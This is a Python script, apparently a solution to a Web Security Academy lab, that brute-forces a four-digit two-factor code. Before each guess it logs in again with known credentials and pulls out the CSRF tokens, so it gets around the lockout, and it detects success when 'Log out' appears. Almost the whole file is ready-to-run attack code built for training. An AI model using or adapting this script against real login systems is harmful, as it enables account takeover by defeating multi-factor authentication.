# python authentication_solution_9.py -t https://0ac7003303080519801e9e8300640087.web-security-academy.net/ -u carlos -p montoya --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time


class AuthenticationExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
    
    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None 

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)
        
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
    
        return res
    
    def login2(self, mfa_code, follow_redirects=False):
        login2_url = f"{self.url}/login2"
        
        res = self.session.get(login2_url)
        csrf_token = self.extract_csrf_token(res.text)
        
        data = {
            "mfa-code": mfa_code,
            "csrf": csrf_token
        }
        
        res = self.session.post(login2_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login2 → {res.status_code}")
    
        return res
    
    def brute_force_mfa_code(self, delay=0):
        """
        Brute-force mfa-code từ 0000 đến 9999
        
        Response thành công:
        - Status code 302 (redirect đến /my-account)
        - KHÔNG chứa "Incorrect security code"
        """
        
        for i in range(10000):
            mfa_code = f"{i:04d}"   # Format 4 chữ số (0000-9999)
            
            print(f"[-] DEBUG: {mfa_code}")
            self.login(username=self.username, password=self.password, follow_redirects=False)
            res = self.login2(mfa_code, follow_redirects=True)
            
            # Kiểm tra response
            if "Log out" in res.text:
                print(f"\n[+] FOUND mfa-code: {mfa_code}")
                print(f"[+] Status code: {res.status_code}")
                print(f"[*] Solved lab!")
                break
            
            # Log mỗi 100 lần
            if (i + 1) % 100 == 0:
                print(f"[*] Tried {i + 1}/10000... (current: {mfa_code})")
            
            # Delay nếu cần (tránh rate limit)
            if delay > 0:
                time.sleep(delay)


def main():
    parser = argparse.ArgumentParser(description="Lab: 2FA bypass using a brute-force attack")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username")
    parser.add_argument("-p", "--password", required=True, help="Valid password")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(
        args.target,
        args.username,
        args.password,
        args.proxy
    )
    
    exploit_bot.brute_force_mfa_code(delay=0)


if __name__ == "__main__":
    main()